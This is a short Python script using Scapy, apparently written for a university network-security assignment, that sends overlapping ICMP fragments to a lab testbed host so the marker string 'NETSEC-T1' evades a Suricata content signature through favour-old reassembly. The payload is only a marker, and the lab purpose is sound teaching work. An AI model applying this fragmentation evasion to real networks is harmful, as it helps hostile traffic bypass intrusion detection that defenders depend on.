#!/usr/bin/env python3
"""Technique 1 - IP fragmentation overlap (MACSH6011 Assignment 2).

Sends four ICMP fragments sharing one IP ID: a benign 'old' fragment and a
later overlapping 'new' fragment carrying the NETSEC-T1 marker. Suricata
reassembles favour-old, so the benign bytes win in the overlap region and the
content signature never sees the marker.

Authorised lab use only - target is the controlled testbed victim 10.0.0.100.
"""
from scapy.all import *
import random

dst = "10.0.0.100"
pid = random.randint(1, 65535)
fragA = IP(dst=dst, id=pid, proto=1, flags="MF", frag=0)/ICMP(type=8, code=0, id=0x1234, seq=1)   # bytes 0-7  header
fragB = IP(dst=dst, id=pid, proto=1, flags="MF", frag=1)/Raw(b"A"*24)                              # bytes 8-31 benign (OLD)
fragC = IP(dst=dst, id=pid, proto=1, flags="MF", frag=2)/Raw(b"NETSEC-T1" + b"AAAAAAA" + b"B"*16)  # bytes 16-47 marker (NEW, overlaps)
fragD = IP(dst=dst, id=pid, proto=1, flags=0,    frag=6)/Raw(b"TAILTAIL")                          # bytes 48-55 tail
send([fragA, fragB, fragC, fragD])
print(f"sent overlap id={pid}")
